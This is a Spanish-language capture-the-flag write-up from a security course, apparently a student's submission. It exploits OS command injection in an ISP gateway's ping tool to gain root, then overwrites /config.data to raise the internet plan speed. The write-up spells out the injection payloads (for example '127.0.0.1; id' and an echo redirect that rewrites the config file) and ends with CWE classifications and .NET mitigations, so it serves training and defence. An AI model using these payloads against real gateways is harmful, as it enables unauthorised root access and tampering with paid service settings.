![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-VII%20RCE%2FSSTI-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-4%20Lab%20FabiFiber-green)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-OS%20Command%20Injection%20(RCE)-critical)
![Estado](https://img.shields.io/badge/Estado-Resuelto%20(is__solved%3Dtrue)-success)

# 🛜 Objetivo 4 — Laboratorio "FabiFiber" (OS Command Injection → root → cambio de plan)

> ℹ️ **Nota:** Entrega del **Módulo VII** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar). Challenge-id `72`. Estado: **Resuelto / registrado en la plataforma (`is_solved: true`)**.

---

## 🧠 Enunciado

> FabiFiber es el único ISP que llega a tu casa, carísimo y malo. En un foro leés que existe una forma de **subir la velocidad de internet**. ¿Podrás subir tu conexión a **1 Giga**?

---

## 🔍 Análisis — el panel de administración del gateway

La app es el **"FabiFiber Gateway Administration"**. Vista *At a Glance*:

- **Provisioned Plan Speed: `30M` (Symmetric Fiber)** ← el valor a cambiar.
- Rutas: `/`, `/hardware`, `/connected_devices`, `/port_forwarding`, `/diagnostic`.
- En `/` (y `/diagnostic`) hay una herramienta de **"Ping"**: `POST /` con `destination_address` + `count1`.

El `destination_address` se pasa **sin sanitizar a un shell** (se ejecuta algo como `ping -c <count1> <destination_address>`) → **OS Command Injection**.

### Confirmación del RCE

```
destination_address = 127.0.0.1; id
```

La salida del ping refleja el resultado del comando inyectado:

```
uid=0(root) gid=0(root) groups=0(root)
```

👉 **RCE como `root`**. Separadores válidos: `;`, newline (el entorno es **BusyBox minimal**: sin `grep/ps/head/rm/env`, sin subshells `()`).

---

## 💥 Explotación — dónde vive el "30M" (el giro del lab)

El error típico es buscar el `30M` en el HTML (`/app/static/index.html`) y concluir que es **estático** y que el contenedor es *read-only* (no hay `sed/tee/cp`, etc.). **Eso es un callejón sin salida.** La clave es que el **estado del plan NO está en el HTML**: el backend lo lee de un **archivo de datos en la raíz**.

Enumerando el working dir (`pwd` → `/`):

```
# ls /
config.data
user.data

# cat /config.data
SPEED=30M

# cat /user.data
USER_ID=FFID_...
```

➡️ El valor mostrado **"Provisioned Plan Speed: 30M"** sale de **`/config.data`** (`SPEED=30M`). Y ese archivo **sí es escribible** por `root` (aunque gran parte del FS sea de solo lectura).

**Sobrescribir el plan** vía el RCE (redirección simple, no hace falta `sed`):

```
destination_address = 127.0.0.1; echo SPEED=1G > /config.data; cat /config.data
→ SPEED=1G
```

Al recargar `/`, el gateway muestra la velocidad mejorada y aparece el **banner de éxito**:

```
FELICITACIONES — Tu velocidad de internet fue mejorada a 1Gbps!
FLAG: <32 hex>
```

El flag (32-hex del `flag-banner`) se envía a `POST /solve-challenge {challengeId:72, code:<flag>}` → **`is_solved: true`** (verificado).

---

## ✅ Resultado

| Dato | Valor |
|---|---|
| Vector | **OS Command Injection** en `destination_address` del Ping (`POST /`) |
| Privilegio | **`uid=0(root)`** |
| Estado del plan | **`/config.data` → `SPEED=30M`** (NO el HTML; el `index.html` es solo presentación) |
| Primitiva de escritura | `echo SPEED=1G > /config.data` (archivo de datos escribible por root) |
| Condición de victoria | velocidad = **1Gbps** → aparece `flag-banner` con la flag |
| **Flag** | registrada en la plataforma — **`is_solved: true`** (32-hex del banner de éxito) |

Juez: **válido** → laboratorio **Resuelto**. ✅ (solve registrado el 29-dic-2026)

> 🧭 **Lección (corrige un análisis previo):** el RCE parecía "de solo lectura" porque se buscaba modificar un HTML estático en un FS read-only. El objeto a modificar era el **archivo de configuración de datos** (`/config.data`), escribible. Antes de declarar "no hay primitiva de escritura", hay que **ubicar el estado real** (archivos de datos, no solo los assets servidos).

---

## 🔓 Vulnerabilidades

1. **OS Command Injection** (CWE-78): input del usuario concatenado a un shell en la función de diagnóstico (ping).
2. **Ejecución como root** (CWE-250, privilegios excesivos): el servicio corre como `uid=0`.
3. **Control de integridad débil del plan**: el "plan contratado" vive en un archivo plano escribible por el proceso web, sin firma ni validación server-side contra una fuente de verdad.

## 🛡️ Mitigación (.NET / buenas prácticas)

- **No construir comandos de shell con input del usuario.** Para "ping", usar una API nativa (`System.Net.NetworkInformation.Ping` en .NET) en vez de invocar un shell. Si hay que ejecutar un binario, pasar argumentos como **array** (`ProcessStartInfo.ArgumentList`), nunca una cadena concatenada, y `UseShellExecute=false`.
- **Validar/allowlist** el `destination_address` (que sea una IP/host válido con regex estricta) antes de usarlo.
- **Mínimo privilegio:** el servicio no debe correr como root; usuario sin permisos de escritura sobre su propia configuración.
- **El plan/velocidad es una decisión de negocio del lado del proveedor**, no un archivo local manipulable: debe venir de un backend de aprovisionamiento autenticado y verificarse server-side (firmado), no de `config.data` editable por el proceso.
- **FS de solo lectura** para todo lo que no sea estado imprescindible; el estado mutable, fuera del alcance de la superficie RCE.
